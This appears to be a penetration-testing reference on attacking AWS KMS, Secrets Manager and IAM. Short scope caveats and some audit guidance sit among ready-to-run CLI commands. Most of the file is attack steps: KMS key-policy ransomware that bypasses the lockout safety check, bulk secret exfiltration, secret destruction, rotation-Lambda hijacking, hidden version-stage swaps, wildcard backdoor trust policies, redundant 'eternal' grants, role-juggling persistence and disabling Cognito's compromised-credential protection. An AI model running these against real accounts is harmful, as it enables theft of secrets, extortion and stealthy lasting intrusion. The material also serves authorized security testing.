
# Cloud AWS Secrets, KMS & IAM Persistence

Scope/ROE and severity caveats: see `cloud-aws-methodology` (incl. the
`ReadOnlyAccess`/Access-Analyzer permission-scoping approach). File-specific: many
techniques are irreversible/noisy (creating IAM users/keys, attaching/replacing
policies, rewriting trust policies, disabling MFA, rotating KMS key policies) —
note exact rollback before mutating. CloudTrail logs almost every API call
(success and deny) — assume everything here is attributable; read-only enum and
non-destructive permission confirmation first.

Directory Services/WorkDocs (AD-backed console, admin-group takeover) lives in `references/federation.md`, not here.

## KMS

Regional. Access is gated by
**key policy** (takes precedence, and — unlike other AWS resource
policies — must explicitly grant the account root `kms:*` or IAM policies
are ineffective on that key) plus IAM policy plus grants.

```bash
aws kms list-keys
aws kms get-key-policy --key-id <id> --policy-name default
aws kms list-grants --key-id <id>
```

### Privesc

**`kms:PutKeyPolicy`** (+ `ListKeys`/`GetKeyPolicy`) — overwrite the
single policy slot on a key to grant your own account/principal `kms:*`:
```bash
aws kms put-key-policy --key-id <id> --policy-name default --policy file:///tmp/policy.json
```

**`kms:CreateGrant`** — delegate specific operations (Decrypt, Encrypt,
GenerateDataKey, ...) to a principal without touching the key policy:
```bash
aws kms create-grant --key-id <id> --grantee-principal <arn> --operations Decrypt
```
Grants can take a couple minutes to propagate unless you pass the
returned grant token immediately for same-call use.

**`kms:CreateKey` + `kms:ReplicateKey`** — replicate a multi-region key
into a new region under an attacker-supplied (permissive) policy.

### Post-exploitation — ransomware and DoS patterns

**KMS ransomware (policy swap)**: overwrite the key policy to grant only
the attacker's account, cutting off the legitimate owner. Requires
`--bypass-policy-lockout-safety-check` (CLI-only — the console blocks
self-lockout). Only affects **customer-managed** keys, not AWS-managed
ones, and once locked out the original account **cannot** `PutKeyPolicy`
back cross-account:
```bash
aws kms put-key-policy --key-id <id> --policy-name default \
  --policy file:///tmp/attacker-only-policy.json --bypass-policy-lockout-safety-check
```

**Generic KMS ransomware**: import your own key material into a new CMK,
re-encrypt the victim's data with it, then delete the CMK — only the
attacker (holding the original imported material) can decrypt going
forward.

**`kms:DeleteImportedKeyMaterial`** — irreversibly (unless re-imported)
disables decryption for CMKs with `Origin=EXTERNAL`.

**`kms:ScheduleKeyDeletion`** (min 7-day wait) / **`kms:DisableKey`** —
availability DoS.

**`kms:DeleteAlias`/`UpdateAlias`** — break or redirect alias-based key
resolution used by dependent services.

**`kms:CancelKeyDeletion` + `kms:EnableKey`** — recover a
pending-deletion key to re-enable decryption (an *access-recovery* primitive
for an attacker who scheduled/found a scheduled deletion).

**`kms:Sign`** — sign arbitrary data with a KMS-held key without ever
exposing the private key — usable for impersonation if something trusts
signatures from that key. **`kms:DeriveSharedSecret`** — compute an ECDH
shared secret from a KMS private key + attacker-supplied public key.

**`kms:DeleteCustomKeyStore`/`DisconnectCustomKeyStore`/`UpdateCustomKeyStore`**
— disable an entire CloudHSM-backed custom key store, DoS-ing every key
in it at once.

### A bare alias or key ID resolves in the writer's account

**Assumption:** a bucket whose default encryption names `alias/<name>` uses the
owner's key. On a cross-account `PutObject`, S3 resolves a bare key ID or alias in the
**writer's** account: the object is encrypted under a key the writer controls and logs, which the
bucket owner may be unable to use; with no such key there, the write fails.
**Signal:** an SSE-KMS `KMSMasterKeyID` that is not an ARN, on a bucket other accounts write to.
**Test** (read-only):
`aws s3api get-bucket-encryption --bucket <b>`, then `head-object` on objects others wrote and
read the account in `SSEKMSKeyId`.
**Proof:** a foreign account's key ARN on the client's
object; a cross-account write as proof only between accounts you own.
**Not it:** a full key ARN in the configuration.
**Siblings:** any short name resolved in the caller's context.

### Persistence

Same `kms:PutKeyPolicy` primitive as privesc, kept as a standing backdoor
grant. **Eternal grants**: create several (e.g. 10, not just 1–2)
identical `CreateGrant`-capable grants on a key and monitor them — if one
is revoked, the others remain and you silently recreate the missing one,
making grant-based access resilient to a single cleanup pass.

## Secrets Manager

```bash
aws secretsmanager list-secrets
aws secretsmanager describe-secret --secret-id <name>
aws secretsmanager get-secret-value --secret-id <name>
```
Secrets are encrypted with a KMS key — reading a KMS-encrypted secret
also requires `kms:Decrypt` on that key (see KMS section above).

### Privesc / direct access

**`secretsmanager:GetSecretValue`** — direct read
(`BatchGetSecretValue` permission alone is *not* sufficient — you still
need `GetSecretValue` per secret).

**`secretsmanager:GetResourcePolicy` + `PutResourcePolicy`** — grant
cross-account/external access to a secret (the external principal also
needs KMS key access):
```bash
aws secretsmanager put-resource-policy --secret-id <name> --resource-policy file:///tmp/policy.json
```

### Mass exfiltration — `BatchGetSecretValue`

Up to 20 secrets per call, sharply reducing call volume vs. iterating
`GetSecretValue` (useful against alerting tuned to call-volume spikes —
though CloudTrail logs a single `BatchGetSecretValue` event naming all of
them):
```bash
aws secretsmanager batch-get-secret-value --secret-id-list <s1> <s2> <s3> \
  --query 'SecretValues[].{Name:Name,Val:SecretString}'
aws secretsmanager batch-get-secret-value --filters Key=tag-key,Values=env --max-results 20
```

### DoS / disruption

```bash
aws secretsmanager put-secret-value --secret-id <name> --secret-string '<bad_value>'      # DoS (old version recoverable)
aws secretsmanager update-secret --secret-id <name> --kms-key-id <attacker-key>            # DoS via key swap (needs UpdateSecret)
aws secretsmanager delete-secret --secret-id <name> --recovery-window-in-days 7            # min 7-day delayed delete
aws secretsmanager delete-resource-policy --secret-id <name>                               # strip access-restricting policy
```
`secretsmanager:RestoreSecret` reverses a pending deletion (7–30 day
window) — combine with `GetSecretValue` to recover "deleted" secrets.

### Persistence

**Rotation-Lambda hijack**: for a secret using Lambda rotation,
`secretsmanager:RotateSecret` lets you rebind the rotation function to an
attacker-controlled Lambda and trigger an immediate rotation — the
malicious function exfiltrates `AWSCURRENT`/`AWSPENDING` during the
rotation steps while keeping the secret's app-facing behavior intact:
```bash
aws secretsmanager rotate-secret --secret-id <arn> --rotation-lambda-arn <attacker_lambda_arn> \
  --rotation-rules '{"ScheduleExpression":"rate(10 days)"}' --rotate-immediately
```

**Version-stage hijacking**: plant an attacker-controlled secret version
under a custom stage label (not `AWSCURRENT`), so it's invisible to normal
consumers, then flip `AWSCURRENT` to it on demand and flip back quickly —
stealthy, repeatable time-of-use compromise:
```bash
aws secretsmanager put-secret-value --secret-id <id> --client-request-token <token> --secret-string '<payload>'
aws secretsmanager update-secret-version-stage --secret-id <id> --version-stage ATTACKER --move-to-version-id <token>
# On demand: move AWSCURRENT to <token>, read, then move it back to the legitimate version id
```

**Cross-region replica-promotion backdoor**: replicate a secret to a
less-monitored region under an attacker-controlled KMS key
(`ReplicateSecretToRegions`), promote the replica to standalone
(`StopReplicationToReplica`), then attach a permissive resource policy —
durable access path that leaves the primary-region secret untouched and
bypasses the primary region's KMS/policy constraints.

## Persistence — IAM identity backdoors

Baseline persistence primitives — the IAM privesc patterns from
`references/iam-enumeration-privesc.md` (create user/keys, group add, policy attach,
MFA tamper) applied as standing access, under low-visibility names:

**Backdoor role trust policy** — add a principal you control (external
account, wildcard) to an existing role's trust policy rather than
creating a new identity:
```json
{"Version":"2012-10-17","Statement":[{"Effect":"Allow",
  "Principal":{"AWS":["*","arn:aws:iam::<attacker_acct>:root"]},"Action":"sts:AssumeRole"}]}
```

**Backdoor policy version** — for a customer-managed policy with version
history, add a permissive version and set it default (applies instantly
to every attached user/group/role); keep an earlier, benign-looking
version around in case of superficial review.

**Roles Anywhere trust anchor** — revoking IAM keys and sessions misses it,
since the secret is a CA key held outside AWS. With
`rolesanywhere:CreateTrustAnchor` and `CreateProfile`, plus a role trusting
`rolesanywhere.amazonaws.com`, certificates the attacker issues keep getting
sessions (helper command in `references/iam-sts-abuse.md`). Audit:
`aws rolesanywhere list-trust-anchors`, `list-profiles`, `list-subjects`: an
anchor whose CA is outside the organization's PKI, or a profile listing broad
roles. Creating one in a client account is persistence: sign-off and removal.

**Backdoor / rogue OIDC identity provider** — trust your own OIDC
provider, or widen an existing GitHub Actions trust condition's `sub`
wildcard (see `references/iam-sts-abuse.md`
§ `sts:AssumeRoleWithSAML` / `sts:AssumeRoleWithWebIdentity`) so workflows you
control can assume the role indefinitely.

**Role-chain juggling** (STS) — configure two roles to mutually
`AssumeRole` each other; each assumption refreshes the credential
expiration, so cycling between them perpetually renews access without
ever touching IAM again. Chained assumptions (assuming a role with a
role's temporary credentials) are capped at 1 hour per hop — see the STS
role-chaining mechanics in `references/iam-sts-abuse.md` § STS role chaining:
```bash
aws sts assume-role --role-arn <role_A> --role-session-name x   # then from role A's creds, assume role B, then A again...
```
[`AWSRoleJuggler`](https://github.com/hotnops/AWSRoleJuggler) (operator-provisioned) automates the
cycle (its `find_circular_trust.py` helper does not cover every
configuration).

**Cognito persistence** — add a controlled User Pool as an identity-pool
IdP, grant/upgrade the unauthenticated or authenticated role and enable
basic-auth flow, or use `cognito-idp:SetRiskConfiguration` with
`EventAction=NO_ACTION` to quietly disable Cognito's compromised-credential
blocking for sign-up/sign-in/password-change events (threat protection
starts audit-only regardless, so check whether full-function mode was
even active).

## Next steps

- Sibling surfaces → `references/federation.md`, `references/iam-enumeration-privesc.md`
- Broader cross-service chaining: see `references/iam-sts-abuse.md`'s Next steps.
